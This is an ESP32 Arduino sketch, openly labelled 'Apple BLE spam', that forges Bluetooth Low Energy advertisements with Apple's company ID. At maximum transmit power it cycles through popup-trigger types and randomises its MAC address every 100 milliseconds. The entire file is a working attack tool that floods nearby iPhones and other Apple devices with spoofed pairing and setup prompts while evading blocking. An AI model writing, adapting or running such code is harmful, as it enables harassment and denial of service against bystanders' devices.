#include <NimBLEDevice.h>
#include "soc/soc.h"
#include "soc/rtc_cntl_reg.h"
#include "esp_gap_ble_api.h"
#include "esp_bt.h"

NimBLEAdvertising *pAdvertising;

NimBLEAdvertisementData getApplePacket() {
    NimBLEAdvertisementData advData;

    uint8_t packet[17];
    uint8_t i = 0;

    packet[i++] = 16;
    packet[i++] = 0xFF;

    // Apple company ID
    packet[i++] = 0x4C;
    packet[i++] = 0x00;

    packet[i++] = 0x0F;
    packet[i++] = 0x05;
    packet[i++] = 0xC1;

    // Many popup trigger types
    const uint8_t types[] = {
        0x27,0x09,0x02,0x1e,0x2b,0x2d,0x2f,
        0x01,0x06,0x20,0xc0,0x0d,0x13,0x0f
    };

    packet[i++] = types[rand() % sizeof(types)];

    // random auth bytes
    esp_fill_random(&packet[i], 3);
    i += 3;

    packet[i++] = 0x00;
    packet[i++] = 0x00;
    packet[i++] = 0x10;

    // more randomization
    esp_fill_random(&packet[i], 3);
    i += 3;

    advData.addData(packet, 17);

    return advData;
}

void setup() {

    WRITE_PERI_REG(RTC_CNTL_BROWN_OUT_REG, 0);

    Serial.begin(115200);
    Serial.println("Starting Apple BLE spam...");

    NimBLEDevice::init("");

    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_DEFAULT, ESP_PWR_LVL_P9);
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);

    pAdvertising = NimBLEDevice::getAdvertising();

    pAdvertising->setMinInterval(0x20);
    pAdvertising->setMaxInterval(0x20);
}

void loop() {

    pAdvertising->stop();

    // random BLE MAC
    uint8_t newAddr[60];
    esp_fill_random(newAddr, 60);
    esp_ble_gap_set_rand_addr(newAddr);

    NimBLEAdvertisementData advData = getApplePacket();
    pAdvertising->setAdvertisementData(advData);

    pAdvertising->start();

    delay(100);  // faster spam
}